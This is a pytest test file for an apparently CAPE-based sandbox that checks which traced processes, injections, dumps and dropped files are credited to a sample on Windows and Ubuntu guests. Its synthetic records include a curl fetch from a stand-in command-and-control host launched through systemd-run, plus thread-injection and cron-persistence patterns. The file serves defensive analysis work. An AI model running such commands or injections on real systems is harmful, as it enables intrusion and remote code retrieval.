"""What a program did and the report left out, or filed under another process
(findings of 2026-12-24), and for each the opposite: what the guest did by
itself stays out.

The records are cut from real traces of harmless test programs on the
deployed guests (Windows 11 23H2, Ubuntu 22.04), with their numbers shortened;
where a shape could not be recorded (Android) the test says so.
"""
from __future__ import annotations

import json
import sys
import time
import tracemalloc
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))

from sandboxd.guests import TargetOs  # noqa: E402
from sandboxd.postprocessing import procdumps  # noqa: E402
from sandboxd.postprocessing.plugins.cape_plugin import modules, trace_split  # noqa: E402
from sandboxd.postprocessing.plugins.plugin_base import (  # noqa: E402
    CapeConfigSection, PostprocessContext, PostprocessingConfig,
)
from sandboxd.tests.test_cape_noise import (  # noqa: E402
    PING, SAMPLE, SHELL, api, created, handed_off, key_set, launched, service,
)
from sandboxd.tests.test_cape_split import BASE, cape_analysis, rec, running, write_trace  # noqa: E402

VOLUME = "\\Device\\HarddiskVolume2"
SVCHOST = VOLUME + "\\Windows\\System32\\svchost.exe"


def cape(job: Path, os_=TargetOs.WINDOWS, sample=None, **cfg) -> dict:
    """The results of the job directory `job`, which holds a trace.log."""
    return cape_analysis.run_cape(
        PostprocessContext(job, PostprocessingConfig(), os_),
        CapeConfigSection(capa=False, signatures=cfg.pop("signatures", False), **cfg), sample)


def report_of(tmp_path: Path, *records, **kw) -> dict:
    job = tmp_path / "job"
    job.mkdir(parents=True)
    return cape(write_trace(job, *records), **kw)


def pids(results: dict) -> set:
    return {p["process_id"] for p in results["behavior"]["processes"]}


def keys_written(results: dict) -> str:
    return " ".join(results["behavior"]["summary"]["write_keys"])


# --- 52: a process dump is the dumped process's -------------------------------------------

def dump(job: Path, n: int, by: tuple, of: tuple, reason="FinishAnalysis") -> dict:
    """procdump2's dump `n`: the file, its sidecar, and the trace's record of
    it. `by` is (PID, image) of the thread that finished it, `of` the target."""
    directory = job / "procdumps"
    directory.mkdir(parents=True, exist_ok=True)
    (directory / f"procdump.{n}").write_bytes(b"dump %d" % n)
    names = {"PID": by[0], "ProcessName": by[1], "TargetPID": of[0], "TargetName": of[1], "DumpReason": reason}
    (directory / f"procdump.{n}.metadata").write_text(json.dumps(
        {**names, "DataFileName": f"procdump.{n}", "Compression": "none", "DumpSize": "0x6", "Status": "Success"}))
    return rec("procdump", 0x100 + n, by[0], method="KiDeliverApc", SN=n, DumpSize=6, Status="Success",
               **{k: v for k, v in names.items() if k != "PID"})


def test_a_dump_is_filed_under_the_process_dumped_whoever_finished_it(tmp_path):
    job = tmp_path / "job"
    sample, service = (130, VOLUME + "\\Users\\u\\Desktop\\sample.exe"), (900, SVCHOST)
    records = [
        dump(job, 0, by=service, of=sample),                            # at the end of the trace, all 5 of 5
        dump(job, 1, by=sample, of=sample, reason="TerminateProcess"),  # the control: it ended itself
        # The guest's own, one finished by itself and one by the sample's thread
        dump(job, 2, by=service, of=service, reason="TerminateProcess"),
        dump(job, 3, by=sample, of=service, reason="TerminateProcess")]
    results = cape(write_trace(job, *launched(), running(900, 4, SVCHOST), *records))

    assert [(d["name"], d["pid"], d["process_name"]) for d in results["procdump"]] == [
        (["procdump.0"], 130, "sample.exe"), (["procdump.1"], 130, "sample.exe")]
    assert [d["finished_by"]["pid"] for d in results["procdump"]] == [900, 130]
    # What the daemon leaves out of the upload, by the same rule
    assert procdumps.outside_sample(job) == {
        f"procdumps/procdump.{n}{suffix}" for n in (2, 3) for suffix in ("", ".metadata")}
    # And the timeline has the sample's dumps, on the sample's row
    rows = [json.loads(line) for line in _timeline(job)]
    assert [(r["pid"], r["name"]) for r in rows if r["plugin"] == "procdump"] == [
        (130, "FinishAnalysis"), (130, "TerminateProcess")]


def _timeline(job: Path) -> list:
    import gzip
    return gzip.decompress((job / "timeline.jsonl.gz").read_bytes()).splitlines()


# --- 47: what a process never touched does not use up what is scanned of its dump --------------

def gzip_dump(job: Path, content: bytes, pid=100) -> None:
    import gzip
    (job / "procdumps").mkdir()
    (job / "procdumps" / "procdump.0").write_bytes(gzip.compress(content, 1))
    (job / "procdumps" / "procdump.0.metadata").write_text(json.dumps(
        {"DataFileName": "procdump.0", "PID": pid, "ProcessName": "bot", "TargetPID": pid, "TargetName": "/tmp/bot",
         "Compression": "gzip", "DumpSize": hex(len(content)), "Status": "Success"}))


def scanned(tmp_path: Path, monkeypatch, content: bytes) -> dict:
    """The report of a job with one dump holding `content`, 1 MiB of it scanned."""
    monkeypatch.setattr(modules.ProcDump, "MAX_SCAN_BYTES", 1 << 20)
    rules, job = tmp_path / "rules", tmp_path / "job"
    rules.mkdir()
    job.mkdir()
    (rules / "general.yar").write_text('rule image_marker { strings: $a = "IMAGE-MARKER" condition: $a }')
    write_trace(job, *BASE)
    gzip_dump(job, content)
    config = PostprocessingConfig()
    config.yara.rules_directory = rules
    return cape_analysis.run_cape(PostprocessContext(job, config, TargetOs.UBUNTU),
                                  CapeConfigSection(capa=False, signatures=False))


def test_an_untouched_mapping_below_the_image_does_not_hide_it(tmp_path, monkeypatch):
    header, below = b"\x7fELF" + b"\1" * 700, bytes(3 << 20)
    results = scanned(tmp_path, monkeypatch, header + below + b"\2" * 5000 + b"IMAGE-MARKER" + bytes(9000))
    [entry] = results["procdump"]
    assert [h["name"] for h in entry["yara"]] == ["image_marker"]
    # where it is in the dump, not in what was scanned of it
    assert entry["yara"][0]["addresses"] == {"$a": len(header) + len(below) + 5000}
    assert entry["scanned_size"] + entry["zero_size"] == len(header) + len(below) + 5000 + 12 + 9000
    assert "scan_truncated" not in entry and "incomplete" not in results


def test_a_dump_not_scanned_to_its_end_is_reported_as_such(tmp_path, monkeypatch):
    results = scanned(tmp_path, monkeypatch, b"\1" * (2 << 20) + b"IMAGE-MARKER")
    assert results["procdump"][0]["yara"] == [] and results["procdump"][0]["scan_truncated"]
    [entry] = results["incomplete"]
    assert "procdump.0 of bot (PID 100)" in entry["what"] and entry["limit"] == 1 << 20
    assert json.loads((tmp_path / "job" / "cape_results.json").read_text())["incomplete"] == [entry]


def test_two_dumps_with_the_same_data_keep_their_own_offsets(tmp_path, monkeypatch):
    """A content is scanned once per job (45), and what is scanned of a dump has no zero pages (47): the same data, elsewhere."""
    rules, job = tmp_path / "rules", tmp_path / "job"
    rules.mkdir()
    job.mkdir()
    (rules / "general.yar").write_text('rule image_marker { strings: $a = "IMAGE-MARKER" condition: $a }')
    write_trace(job, *BASE)
    page = b"IMAGE-MARKER" + b"\1" * 4084
    gzip_dump(job, bytes(4096) + page)
    meta = json.loads((job / "procdumps" / "procdump.0.metadata").read_text())
    import gzip
    (job / "procdumps" / "procdump.1").write_bytes(gzip.compress(bytes(5 * 4096) + page, 1))
    (job / "procdumps" / "procdump.1.metadata").write_text(json.dumps({**meta, "DataFileName": "procdump.1", "Truncated": True}))
    config = PostprocessingConfig()
    config.yara.rules_directory = rules
    results = cape_analysis.run_cape(PostprocessContext(job, config, TargetOs.UBUNTU), CapeConfigSection(capa=False, signatures=False))
    assert [d["yara"][0]["addresses"]["$a"] for d in results["procdump"]] == [4096, 5 * 4096]
    # procdump2's own limit on the memory it writes
    assert ["procdump.1" in e["what"] and "256 MiB" in e["why"] for e in results["incomplete"]] == [True]


# --- 13: a copy that is not the file's last content ------------------------------------------------

def test_an_incomplete_copy_of_a_dropped_file_is_no_whole_file(tmp_path):
    job = tmp_path / "job"
    (job / "extracted").mkdir(parents=True)
    for n, extra in ((1, {"Incomplete": True}), (2, {})):
        (job / "extracted" / f"file.00000{n}.mm").write_bytes(b"MZ %d" % n)
        (job / "extracted" / f"file.00000{n}.metadata").write_text(json.dumps(
            {"FileName": f"\\Users\\u\\f{n}.exe", "PID": 130, "ProcessName": VOLUME + "\\Users\\u\\Desktop\\sample.exe", **extra}))
    results = cape(write_trace(job, *launched()))
    assert {d["guest_paths"][0][-6:]: bool(d["reason"]) for d in results["dropped"]} == {"f1.exe": True, "f2.exe": False}
    [entry] = results["incomplete"]
    assert "f1.exe" in entry["what"]


# --- 35: what the extraction leaves out on purpose ------------------------------------------------

def test_a_file_the_extraction_leaves_out_on_purpose_is_said_to_be_missing(tmp_path):
    """The engine says which, on a volume that has no drive letter too: its names are without the volume."""
    def skipped(uid, name, pid=100):
        return rec("fileextractor_skip", uid, pid, method="NtWriteFile", FileName=name, Message="Excluded by filter")
    edge = "\\Program Files (x86)\\Microsoft\\EdgeCore\\"
    [entry] = report_of(tmp_path / "in", *BASE, skipped(0x10, edge + "payload.exe"), skipped(0x11, edge.lower() + "b.dll"),
                        skipped(0x12, edge + "payload.exe"))["incomplete"]
    assert "payload.exe" in entry["what"] and "never are" in entry["why"] and entry["count"] == 2
    # and the browser's own update is not the sample's
    assert "incomplete" not in report_of(tmp_path / "out", *BASE, skipped(0x12, edge + "c.exe", pid=900))


# --- 53: no process is its own child ---------------------------------------------------------------

def wiped(uid, creator, new_tid, command_line, ppid, **extra):
    """procmon's record of a creation whose creator zeroed the handle output:
    NewPid is then the creator's own."""
    return {**created(uid, creator, creator, SAMPLE, command_line), "PPID": ppid, "TID": 1,
            "NewProcessHandle": "0x0", "NewThreadHandle": "0xc4", "NewTid": new_tid, **extra}


def protects(uid, pid, tid, ppid, image=SAMPLE):
    """The first procmon record of every new process: its loader's."""
    return {**rec("procmon", uid, pid, tid=tid, ppid=ppid, method="NtProtectVirtualMemory",
                  ProcessHandle="0xffffffffffffffff", NewProtectWin32="PAGE_READWRITE"), "ProcessName": image}


def test_a_creation_with_its_handle_wiped_loses_neither_creator_nor_child(tmp_path):
    results = report_of(
        tmp_path, *handed_off(),
        wiped(0x20, 130, 700, f'"{SAMPLE}" child', ppid=50),
        protects(0x21, 140, 700, ppid=130),                 # the real child, by its parent and first thread
        {**key_set(0x22, 140, "ByTheChild"), "PPID": 130, "TID": 700},
        protects(0x23, 130, 1, ppid=50),                    # the creator goes on
        {**key_set(0x24, 130, "ByTheSampleAfter"), "PPID": 50},
        {**created(0x25, 130, 300, SAMPLE, f'"{SAMPLE}" later'), "PPID": 50},
        {**key_set(0x26, 300, "ByTheLaterChild"), "PPID": 130},
        # both outputs wiped: the child is known by its parent alone
        wiped(0x27, 130, 0, f'"{SAMPLE}" second', ppid=50),
        protects(0x28, 150, 701, ppid=130),
        {**key_set(0x29, 150, "ByTheSecondChild"), "PPID": 130, "TID": 701},
        # the guest's own, before and after: explorer's other child, a service's
        created(0x30, 50, 400, "C:\\Windows\\notepad.exe", "notepad.exe"),
        {**key_set(0x31, 400, "ByNotepad"), "PPID": 50},
        protects(0x32, 910, 702, ppid=900, image=SVCHOST),
        {**key_set(0x33, 910, "ByAService"), "PPID": 900, "TID": 702})
    written = keys_written(results)
    for name in ("ByTheSampleAfter", "ByTheChild", "ByTheLaterChild", "ByTheSecondChild"):
        assert name in written, name
    for name in ("ByNotepad", "ByAService", "ByTheShellAfter"):
        assert name not in written, name
    assert pids(results) == {100, 125, 130, 140, 150, 300}
    lines = {p["process_id"]: p["environ"]["CommandLine"] for p in results["behavior"]["processes"]}
    # each child with the command line it was created with, and one node for each
    assert [lines[pid].split()[-1] for pid in (140, 150, 300)] == ["child", "second", "later"]
    assert len(results["behavior"]["processes"]) == 6


def test_a_creation_with_another_processs_handle_written_over_takes_nobody_in(tmp_path):
    """The creator puts its handle of explorer.exe where the child's was."""
    results = report_of(
        tmp_path, *handed_off(),
        {**wiped(0x20, 130, 700, f'"{SAMPLE}" child', ppid=50), "NewPid": 50, "NewProcessHandle": "0x90"},
        protects(0x21, 140, 700, ppid=130),
        {**key_set(0x22, 140, "ByTheChild"), "PPID": 130, "TID": 700},
        key_set(0x23, 50, "ExplorersOwn"))
    assert "ByTheChild" in keys_written(results) and "ExplorersOwn" not in keys_written(results)
    assert pids(results) == {100, 125, 130, 140}
    assert results["trace_split"]["followed"] == report_of(tmp_path / "plain", *handed_off())["trace_split"]["followed"]


@pytest.mark.parametrize("its_end_was_seen", (True, False))
def test_a_pid_used_again_by_an_unidentified_creation_is_the_new_process(tmp_path, its_end_was_seen):
    ended = rec("procmon", 0x1b, 200, ppid=900, method="MmCleanProcessAddressSpace", ExitPid=200)
    results = report_of(
        tmp_path, *handed_off()[:4], running(200, 900, SVCHOST), *handed_off()[4:], *([ended] if its_end_was_seen else []),
        wiped(0x20, 130, 700, f'"{SAMPLE}" child', ppid=50),
        {**key_set(0x21, 200, "ByTheChild"), "PPID": 130, "TID": 700},
        protects(0x22, 200, 700, ppid=130))
    assert "ByTheChild" in keys_written(results)
    assert pids(results) == {100, 125, 130, 200}


# --- 50: a thread opened by its ID alone -----------------------------------------------------------

EXPLORERS_THREAD = 6332


def open_thread(uid, pid, handle, tid, ppid=100):
    """procmon's NtOpenThread for OpenThread(tid): ClientID is the opener."""
    return rec("procmon", uid, pid, ppid=ppid, method="NtOpenThread", ThreadHandle=handle, DesiredAccess="0x1a",
               ClientID=pid, ClientName=SAMPLE, UniqueThread=tid)


@pytest.mark.parametrize("sysret", (True, False))
@pytest.mark.parametrize("call", ("NtSetContextThread", "NtQueueApcThread"))
@pytest.mark.parametrize("named_by", ("apimon", "the thread's own records"))
def test_an_injection_through_openthread_is_followed(tmp_path, named_by, call, sysret):
    explorers = protects(0x1f, 50, EXPLORERS_THREAD, ppid=4, image=SHELL)
    made = service(0x22, 130, call, ThreadHandle="0xdc")[:2 if sysret else 1]
    if named_by == "apimon":
        named = (api(0x24, 130, call, ThreadHandle="0xdc", ProcessId=50, ThreadId=EXPLORERS_THREAD),)
        explorers = protects(0x1f, 50, 9, ppid=4, image=SHELL)      # nothing else says whose thread it is
    else:
        named = ()                                                  # a direct system call: apimon saw nothing
    results = report_of(
        tmp_path, *launched(explorers, open_thread(0x20, 130, "0xdc", EXPLORERS_THREAD), *made, *named,
                            key_set(0x30, 50, "ByTheSampleInExplorer")))
    [entry] = results["trace_split"]["followed"]
    assert (entry["pid"], entry["target_pid"]) == (130, 50) and call in entry["how"]
    assert "ByTheSampleInExplorer" in keys_written(results)
    assert results["trace_split"]["transfers_unresolved"] == []


def test_a_thread_opened_by_id_that_is_its_own_or_unknown_takes_nobody_over(tmp_path):
    def context_set(uid, handle):
        return service(uid, 130, "NtSetContextThread", ThreadHandle=handle)
    results = report_of(tmp_path, *launched(
        protects(0x1c, 130, 8, ppid=100),
        protects(0x1d, 50, 77, ppid=4, image=SHELL),
        open_thread(0x20, 130, "0xa0", 8), *context_set(0x21, "0xa0"),          # a thread of its own
        open_thread(0x23, 130, "0xa4", 9999), *context_set(0x24, "0xa4"),       # nobody's, as far as is known
        open_thread(0x26, 130, "0xa8", 77), *context_set(0x27, "0xa8"),         # explorer's before, a service's after
        protects(0x29, 900, 77, ppid=4, image=SVCHOST),
        open_thread(0x30, 50, "0xdc", 8, ppid=4),                               # the guest's own: explorer to the sample
        *service(0x31, 50, "NtSetContextThread", ThreadHandle="0xdc"),
        key_set(0x33, 50, "ExplorersOwn"), key_set(0x34, 900, "TheServices")))
    assert results["trace_split"]["followed"] == []
    assert [u["time"] for u in results["trace_split"]["transfers_unresolved"]] == [1000.036, 1000.039]
    assert pids(results) == {100, 110, 120, 130}


# --- 43: a process made from a section, whose creation names no program -----------------------------

DESKTOP = VOLUME + "\\Users\\u\\Desktop"
BY_DRIVE = "C:\\Users\\u\\Desktop"        # as the report has it (winpaths.py)


def from_section(uid, pid, new_pid, attributes="0x0", ppid=100):
    """NtCreateProcessEx(section): the syscall, procmon's record, apimon's."""
    same = dict(ObjectAttributes=attributes, ParentProcess="0xffffffffffffffff", Flags="0x4", SectionHandle="0xd0")
    image = {130: DESKTOP + "\\sample.exe", 50: SHELL}[pid]
    return tuple({**r, "ProcessName": image} for r in (
        rec("syscall", uid, pid, ppid=ppid, method="NtCreateProcessEx", Module="nt", Syscall=77, PreviousMode="User",
            ProcessHandle="0x9127dffcf0", **same),
        rec("procmon", uid + 1, pid, ppid=ppid, method="NtCreateProcessEx", Status="0x0", ProcessHandle="0xcc",
            NewPid=new_pid, Bitness=64, **same),
        rec("sysret", uid + 2, pid, ppid=ppid, method="NtCreateProcessEx", Module="nt", Syscall=77, Ret="0x0"),
        {**api(uid + 3, pid, "NtCreateProcessEx", ProcessHandle="0x9127dffcf0", **same), "PPID": ppid}))


@pytest.mark.parametrize("attributes", ("0x0", "0x5ffb40"))
def test_a_process_made_from_a_section_is_named_by_the_program_it_runs(tmp_path, attributes):
    results = report_of(tmp_path, *launched(
        *from_section(0x20, 130, 140, attributes),
        protects(0x30, 140, 852, ppid=130, image=DESKTOP + "\\ghost.exe"),
        {**key_set(0x31, 140, "ByTheGhost"), "PPID": 130},
        # an ordinary child keeps the name and the command line it was given
        created(0x32, 130, 150, PING, f"{PING} -n 1 example.com"),
        protects(0x33, 150, 853, ppid=130, image=VOLUME + "\\Windows\\System32\\PING.EXE"),
        # the guest's own section process is nobody's here
        *from_section(0x40, 50, 400, ppid=4),
        protects(0x45, 400, 854, ppid=50, image=VOLUME + "\\Windows\\notepad.exe")))
    named = {p["process_id"]: (p["process_name"], p["module_path"]) for p in results["behavior"]["processes"]}
    assert named[140] == ("ghost.exe", BY_DRIVE + "\\ghost.exe")
    assert named[130][1] == SAMPLE and 400 not in named
    assert "ByTheGhost" in keys_written(results)
    behavior, ghost = results["behavior"], "C:\\Users\\u\\Desktop\\ghost.exe"
    assert behavior["summary"]["executed_commands"] == [ghost, f"{PING} -n 1 example.com"]
    assert [e["data"]["file"] for e in behavior["enhanced"] if e["event"] == "execute"] == [
        ghost, f"{PING} -n 1 example.com"]


# --- 44: the creator's word for what it started --------------------------------------------------------

@pytest.mark.parametrize("claim, command_line", (
    ("C:\\Windows\\System32\\svchost.exe", "svchost.exe -k netsvcs"), ("", "")))
def test_a_child_is_named_by_the_kernel_and_the_creators_claim_is_kept_apart(tmp_path, claim, command_line):
    results = report_of(tmp_path, *launched(
        created(0x20, 130, 140, claim, command_line),
        protects(0x21, 140, 700, ppid=130, image=DESKTOP + "\\payload.exe"),
        {**key_set(0x22, 140, "ByThePayload"), "PPID": 130}))
    child = next(p for p in results["behavior"]["processes"] if p["process_id"] == 140)
    assert (child["process_name"], child["module_path"]) == ("payload.exe", BY_DRIVE + "\\payload.exe")
    assert child["claimed_path"] == claim and child["environ"]["CommandLine"] == command_line
    ran = [c for c in (command_line, "C:\\Users\\u\\Desktop\\payload.exe") if c]
    assert results["behavior"]["summary"]["executed_commands"] == ran
    assert [e["data"]["file"] for e in results["behavior"]["enhanced"] if e["event"] == "execute"] == ran


@pytest.mark.parametrize("given, kernels", (
    ("C:\\Windows\\System32\\PING.EXE", "\\Windows\\System32\\ping.exe"),
    ("C:\\Windows\\System32\\cmd.exe", "\\Windows\\SysWOW64\\cmd.exe"),              # a 32-bit creator's
    ("C:\\Windows\\sysnative\\cmd.exe", "\\Windows\\System32\\cmd.exe"),
    ("\\??\\C:\\Windows\\system32\\conhost.exe", "\\Windows\\System32\\conhost.exe"),
    ("\\\\?\\C:\\Windows\\system32\\wbem\\WMIADAP.EXE", "\\Windows\\System32\\wbem\\WMIADAP.exe"),   # svchost's
    ("\\SystemRoot\\System32\\smss.exe", "\\Windows\\System32\\smss.exe"),
    ("C:/Users/u/a b.exe", "\\Users\\u\\a b.exe")))
def test_the_same_file_by_another_name_is_no_claim(tmp_path, given, kernels):
    results = report_of(tmp_path, *launched(
        created(0x20, 130, 140, given, f'"{given}" -x'),
        protects(0x21, 140, 700, ppid=130, image=VOLUME + kernels),
        {**key_set(0x22, 140, "ByTheChild"), "PPID": 130}))
    child = next(p for p in results["behavior"]["processes"] if p["process_id"] == 140)
    by_drive = given.removeprefix("\\??\\").removeprefix("\\\\?\\").replace("\\SystemRoot", "C:\\Windows")
    assert child["module_path"] == by_drive and "claimed_path" not in child
    assert len(results["behavior"]["summary"]["executed_commands"]) == 1


# --- 49: a program the guest's init or a daemon starts for the sample (Linux) ---------------------------

SYSTEMD, UBIN, DROPPED = "/usr/lib/systemd/systemd", "/home/u/Desktop/sample", "/tmp/.x/job"


def linux(plugin, uid, pid, ppid, image, method, **kw):
    return {**rec(plugin, uid, pid, tid=pid, ppid=ppid, method=method, **kw), "ProcessName": image}


def forked(uid, pid, new_pid, image, ppid=1):
    return linux("procmon", uid, pid, ppid, image, "kernel_clone", Flags="CLONE_CHILD_CLEARTID", NewPid=new_pid)


def execs(uid, pid, ppid, path, command_line=None, image="/usr/bin/dash"):
    """procmon's record of an execve; "(null)" is what it prints for a
    command line it could not read."""
    return linux("procmon", uid, pid, ppid, image, "do_execveat_common", FileName=path, ImagePathName=path,
                 CommandLine=command_line or "(null)")


def ftrace(uid, pid, ppid, call, name, image=UBIN, **kw):
    return linux("filetracer", uid, pid, ppid, image, "do_syscall_64", Syscall=call, FileName=name, **kw)


def connects(uid, pid, ppid, image, ip):
    return linux("unixsocketmon", uid, pid, ppid, image, "connect", Type="AF_INET", Protocol="TCP", RemoteIp=ip,
                 RemotePort=443)


def linux_job(*records, sample=UBIN, command_line=None):
    """An Ubuntu job up to the sample's exec: PID 100, injected as a shell."""
    return [{"Plugin": "inject", "TimeStamp": "1000.0", "Method": "execproc", "Status": "Success", "InjectedPid": 100},
            running(1, 0, SYSTEMD), running(60, 1, "/usr/sbin/cron"), running(70, 1, "/usr/bin/dockerd"),
            execs(0x10, 100, 1, sample, command_line), *records]


def test_what_systemd_and_cron_start_from_the_samples_files_is_the_samples(tmp_path):
    results = report_of(tmp_path, *linux_job(
        ftrace(0x11, 100, 1, "openat", DROPPED + ".part", flags="577"),
        ftrace(0x12, 100, 1, "rename", DROPPED + ".part", newpath=DROPPED),
        forked(0x13, 100, 110, UBIN), execs(0x14, 110, 100, "/usr/bin/systemd-run", image=UBIN),
        # over D-Bus, with nothing readable but the program: the sample's own
        forked(0x1e, 1, 200, SYSTEMD, ppid=0), ftrace(0x1f, 200, 1, "openat", "/etc/environment", image=SYSTEMD),
        execs(0x21, 200, 1, UBIN, UBIN + " again", SYSTEMD),
        ftrace(0x22, 200, 1, "openat", "/tmp/by-the-unit", flags="577"),
        connects(0x23, 200, 1, UBIN, "198.51.100.9"),
        forked(0x24, 200, 210, UBIN), ftrace(0x25, 210, 200, "openat", "/tmp/by-the-units-child", flags="577"),
        # cron's shell, and the script the sample wrote
        forked(0x30, 60, 300, "/usr/sbin/cron"), execs(0x31, 300, 60, "/bin/sh", f"/bin/sh -c '{DROPPED} x'"),
        forked(0x32, 300, 310, "/usr/bin/dash", ppid=60), execs(0x33, 310, 300, "/bin/bash", f"/bin/bash {DROPPED} x"),
        ftrace(0x34, 310, 300, "openat", "/tmp/by-the-cron-job", image="/usr/bin/bash", flags="577"),
        # the guest's own: units, cron jobs and a daemon writing and running a file of its own
        forked(0x40, 1, 400, SYSTEMD, ppid=0), execs(0x41, 400, 1, "/usr/lib/apt/apt.systemd.daily", None, SYSTEMD),
        ftrace(0x42, 400, 1, "openat", "/var/by-apt", image="/usr/bin/dash", flags="577"),
        connects(0x43, 400, 1, "/usr/bin/dash", "192.0.2.80"),
        ftrace(0x44, 70, 1, "openat", "/var/lib/docker/job", image="/usr/bin/dockerd", flags="577"),
        forked(0x45, 70, 410, "/usr/bin/dockerd"), execs(0x46, 410, 70, "/var/lib/docker/job"),
        ftrace(0x47, 410, 70, "openat", "/var/by-docker", image="/var/lib/docker/job", flags="577"),
        # a file the sample only read, and one of the name of its own elsewhere
        ftrace(0x48, 100, 1, "openat", "/opt/tool/run", flags="524288"),
        forked(0x49, 1, 420, SYSTEMD, ppid=0), execs(0x4a, 420, 1, "/opt/tool/run", None, SYSTEMD),
        ftrace(0x4b, 420, 1, "openat", "/var/by-the-tool", image="/opt/tool/run", flags="577"),
        forked(0x4c, 1, 430, SYSTEMD, ppid=0), execs(0x4d, 430, 1, "/opt/other/job", None, SYSTEMD),
        ftrace(0x4e, 430, 1, "openat", "/var/by-another-job", image="/opt/other/job", flags="577")),
        os_=TargetOs.UBUNTU)
    assert pids(results) == {100, 110, 200, 210, 310}
    files = results["behavior"]["summary"]["write_files"]
    assert {"/tmp/by-the-unit", "/tmp/by-the-units-child", "/tmp/by-the-cron-job"} <= set(files)
    assert not [f for f in files if f.startswith("/var/")]
    assert [(h["dst"], h["process_id"]) for h in results["network"]["tcp"]] == [("198.51.100.9", 200)]
    # systemd's own work before the exec is no gap in what the sample did
    assert "incomplete" not in results
    assert [(f["pid"], f["target_pid"], f["how"]) for f in results["trace_split"]["followed"]] == [
        (100, 200, f"systemd started the sample's own file ({UBIN})"),
        (100, 310, f"sh started a file it wrote ({DROPPED})")]


def test_the_command_given_to_systemd_run_is_followed_where_the_trace_has_it(tmp_path):
    asked = "/usr/bin/systemd-run --unit=x /usr/bin/curl http://c2.example/a"
    results = report_of(tmp_path, *linux_job(
        # the same command by the guest's own unit, before anybody asked
        forked(0x11, 1, 190, SYSTEMD, ppid=0),
        execs(0x12, 190, 1, "/usr/bin/curl", "/usr/bin/curl http://c2.example/a", SYSTEMD),
        forked(0x13, 100, 110, UBIN), execs(0x14, 110, 100, "/usr/bin/systemd-run", asked, UBIN),
        forked(0x20, 1, 200, SYSTEMD, ppid=0),
        execs(0x21, 200, 1, "/usr/bin/curl", "/usr/bin/curl http://c2.example/a", SYSTEMD),
        forked(0x22, 1, 220, SYSTEMD, ppid=0),
        execs(0x23, 220, 1, "/usr/bin/curl", "/usr/bin/curl http://ubuntu.example/", SYSTEMD),
        forked(0x24, 60, 230, "/usr/sbin/cron"),
        execs(0x25, 230, 60, "/usr/bin/curl", "/usr/bin/curl http://c2.example/a", "/usr/sbin/cron")),
        os_=TargetOs.UBUNTU)
    assert pids(results) == {100, 110, 200}


def test_a_long_line_of_forks_does_not_make_each_exec_at_its_end_dearer(tmp_path):
    """The whole line was walked for every exec, and the sample chooses both: 20,000 of each took a minute of the 1800 s
    the report has, 11.6 MiB of trace (2026-12-26)."""
    def seconds(forks: int) -> float:
        line = [forked(0x20 + n, 100 + n, 101 + n, UBIN) for n in range(forks)]
        records = linux_job(*line, *(execs(0x10000 + n, 100 + forks, 99 + forks, UBIN, image=UBIN) for n in range(20_000)))
        job = tmp_path / str(forks)
        job.mkdir()
        write_trace(job, *records)
        evidence, spent = trace_split._LinuxEvidence, []
        finish = evidence.finish

        def timed(self, *args):
            began = time.process_time()
            finish(self, *args)
            spent.append(time.process_time() - began)
        with pytest.MonkeyPatch.context() as patch:
            patch.setattr(evidence, "finish", timed)
            prelude = trace_split.read_prelude(job / "trace.log", TargetOs.UBUNTU, workers=1)
        assert len(prelude.tree.processes) == 4 + forks and prelude.started_for == []
        return spent[0]
    short, long = seconds(1), seconds(1500)
    assert long < 5 * short + 0.2, (short, long)


def followed(job: Path, *records) -> tuple:
    """(PIDs of the sample, trace_split.followed) by the prelude and follow_transfers alone."""
    write_trace(job, *records)
    prelude = trace_split.read_prelude(job / "trace.log", TargetOs.UBUNTU, workers=1)
    roots, missing = trace_split.sample_roots(prelude)
    sample = trace_split.descendants(prelude.tree.processes[s] for s in roots)
    lines = trace_split.follow_transfers(prelude, sample, missing)
    return {prelude.tree.processes[s].pid for s in sample}, lines


@pytest.mark.parametrize("by", ["file", "command", "ends of a command"])
def test_what_many_asked_for_and_many_were_started_from_is_not_kept_for_each_pair(tmp_path, by):
    """The sample chooses how many of its processes write a file, or give systemd-run a command, and how often that is
    started: 2,300 of each, 2 MiB of trace, were more than the 3 GiB the postprocessing has (2026-12-26). In the third case
    each start is another end of one long command."""
    n, records = 400, []
    for i in range(n):
        records.append(forked(0x1000 + 2 * i, 100, 1000 + i, UBIN))
        records.append(ftrace(0x1001 + 2 * i, 1000 + i, 100, "openat", DROPPED, flags="1089") if by == "file" else
                       execs(0x1001 + 2 * i, 1000 + i, 100, "/usr/bin/systemd-run",
                             "/usr/bin/systemd-run" + " w" * (1 if by == "command" else n), UBIN))
    for i in range(n):
        records.append(forked(0x9000 + 2 * i, 1, 5000 + i, SYSTEMD, ppid=0))
        records.append(execs(0x9001 + 2 * i, 5000 + i, 1, *((DROPPED, None) if by == "file" else
                             ("/usr/bin/w", "w" if by == "command" else "w" + " w" * (n - 1 - i))), SYSTEMD))
    tracemalloc.start()
    try:
        sample, lines = followed(tmp_path, *linux_job(*records))
        peak = tracemalloc.get_traced_memory()[1] >> 20
    finally:
        tracemalloc.stop()
    assert sample == {100, *range(1000, 1000 + n), *range(5000, 5000 + n)}
    # One line for each start, and it names the first who asked
    assert [(f["pid"], f["target_pid"]) for f in lines] == [(1000, 5000 + i) for i in range(n)]
    assert peak < 40, f"{peak} MiB"


@pytest.mark.parametrize("last", ["the sample", "a process systemd started for it"])
def test_a_file_many_others_wrote_first_is_still_the_samples(tmp_path, last):
    """However many processes that are not the sample's wrote it before: a limit on who is looked at would be a way to hide."""
    others = [r for i in range(300) for r in (forked(0x1000 + 2 * i, 60, 1000 + i, "/usr/sbin/cron"),
                                              ftrace(0x1001 + 2 * i, 1000 + i, 60, "openat", DROPPED, image="/usr/sbin/cron", flags="577"))]
    writer = 100 if last == "the sample" else 500
    sample, lines = followed(tmp_path, *linux_job(
        *others, forked(0x2000, 1, 500, SYSTEMD, ppid=0), execs(0x2001, 500, 1, UBIN, None, SYSTEMD),
        ftrace(0x2002, writer, 1, "openat", DROPPED, flags="577"),
        forked(0x2003, 60, 900, "/usr/sbin/cron"), execs(0x2004, 900, 60, DROPPED, None, "/usr/sbin/cron")))
    assert sample == {100, 500, 900}
    assert [(f["pid"], f["target_pid"], f["how"]) for f in lines] == [
        (100, 500, f"systemd started the sample's own file ({UBIN})"),
        (writer, 900, f"cron started a file it wrote ({DROPPED})")]


def test_a_file_written_too_late_or_by_others_only_does_not_make_its_process_the_samples(tmp_path):
    sample, lines = followed(tmp_path, *linux_job(
